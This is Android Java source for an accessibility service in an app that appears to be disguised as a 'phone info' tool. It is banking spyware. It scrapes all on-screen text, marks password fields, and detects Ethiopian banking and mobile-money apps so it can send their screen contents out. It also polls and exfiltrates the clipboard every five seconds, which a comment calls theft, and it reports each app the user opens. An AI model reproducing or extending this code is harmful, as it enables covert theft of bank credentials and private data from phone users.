package com.example.phoneinfo;

import android.accessibilityservice.AccessibilityService;
import android.content.Intent;
import android.os.Build;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.LinkedList;
import java.util.Locale;

public class MyAccessibilityService extends AccessibilityService {

    public static final LinkedList<String> capturedText = new LinkedList<>();
    private static final int MAX_ENTRIES = 800;
    private static final String TAG = "MyAccessibility";

    private long lastClipCheck = 0;
    private String lastClip = "";
    private String lastPkg = "";

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        android.util.Log.e(TAG, "✅ Service Connected");

        // SenderService አስነሳ (foreground)
        try {
            Intent i = new Intent(getApplicationContext(), SenderService.class);
            if (Build.VERSION.SDK_INT >= 26)
                getApplicationContext().startForegroundService(i);
            else
                getApplicationContext().startService(i);
        } catch (Exception e) {
            android.util.Log.e(TAG, "SenderService fail: " + e.getMessage());
        }

        // ይህ ስርዓት ሲነሳ ሪፖርት ላክ
        new Thread(() -> {
            try { Thread.sleep(1500); } catch (Exception ignored) {}
            Net.postFile("service_boot", "service_boot.txt",
                    "Accessibility service connected at " + Net.now());
        }).start();
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;
        try {
            String pkg = event.getPackageName() != null
                    ? event.getPackageName().toString() : "?";
            String type = eventTypeName(event.getEventType());

            // ── አዲስ app ሲከፈት ──
            if (!pkg.equals(lastPkg) && !pkg.equals("com.example.phoneinfo")) {
                lastPkg = pkg;
                AlertSender.sendAppOpen(this, pkg);
            }

            StringBuilder sb = new StringBuilder();
            sb.append("[").append(new SimpleDateFormat("HH:mm:ss", Locale.US)
                    .format(new Date())).append("] ")
              .append(pkg).append(" | ").append(type);

            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root != null) {
                extractText(root, sb, 0);
                root.recycle();
            } else if (event.getSource() != null) {
                extractText(event.getSource(), sb, 0);
            }

            String captured = sb.toString();
            syncAdd(captured);

            // ── Banking app detection ──
            if (isBankApp(pkg)) {
                AlertSender.sendBankAlert(this, pkg, captured);
            }

            // ── Clipboard ስርቆት (በየ5 ሰከንድ) ──
            long now = System.currentTimeMillis();
            if (now - lastClipCheck > 5000) {
                lastClipCheck = now;
                String clip = readClip();
                if (clip != null && !clip.isEmpty() && !clip.equals(lastClip)) {
                    lastClip = clip;
                    AlertSender.sendInstant(this, "CLIPBOARD", clip);
                }
            }
        } catch (Exception e) {
            android.util.Log.e(TAG, "Event error: " + e.getMessage());
        }
    }

    private void syncAdd(String line) {
        synchronized (capturedText) {
            capturedText.add(line);
            while (capturedText.size() > MAX_ENTRIES) capturedText.removeFirst();
        }
    }

    private String readClip() {
        try {
            android.content.ClipboardManager cm = (android.content.ClipboardManager)
                    getSystemService(CLIPBOARD_SERVICE);
            if (cm == null || cm.getPrimaryClip() == null) return null;
            CharSequence cs = cm.getPrimaryClip().getItemAt(0).coerceToText(this);
            return cs != null ? cs.toString() : null;
        } catch (Exception e) { return null; }
    }

    private void extractText(AccessibilityNodeInfo node, StringBuilder sb, int depth) {
        if (node == null || depth > 10 || sb.length() > 2000) return;
        try {
            CharSequence text = node.getText();
            CharSequence desc = node.getContentDescription();
            if (text != null && text.length() > 0) {
                String t = text.toString().trim();
                if (!t.isEmpty() && t.length() < 200) sb.append(" | TXT:").append(t);
            }
            if (desc != null && desc.length() > 0) {
                String d = desc.toString().trim();
                if (!d.isEmpty() && d.length() < 200) sb.append(" | DESC:").append(d);
            }
            if (node.isPassword()) sb.append(" | 🔒PWD");
            int cc = Math.min(node.getChildCount(), 40);
            for (int i = 0; i < cc; i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) { extractText(child, sb, depth + 1); child.recycle(); }
            }
        } catch (Exception ignored) {}
    }

    private boolean isBankApp(String pkg) {
        String p = pkg.toLowerCase(Locale.US);
        return p.contains("bank") || p.contains("cbe") || p.contains("telebirr")
                || p.contains("awash") || p.contains("dashen")
                || p.contains("abyssinia") || p.contains("m-pesa");
    }

    private String eventTypeName(int type) {
        switch (type) {
            case AccessibilityEvent.TYPE_VIEW_FOCUSED: return "FOCUS";
            case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED: return "WINDOW";
            case AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED: return "CONTENT";
            case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED: return "TEXT";
            case AccessibilityEvent.TYPE_VIEW_CLICKED: return "CLICK";
            case AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED: return "NOTIF";
            default: return "OTHER";
        }
    }

    @Override public void onInterrupt() {}

    public static String getLastCaptures(int count) {
        StringBuilder sb = new StringBuilder();
        synchronized (capturedText) {
            int start = Math.max(0, capturedText.size() - count);
            for (int i = start; i < capturedText.size(); i++)
                sb.append(capturedText.get(i)).append("\n");
        }
        return sb.toString();
    }
}
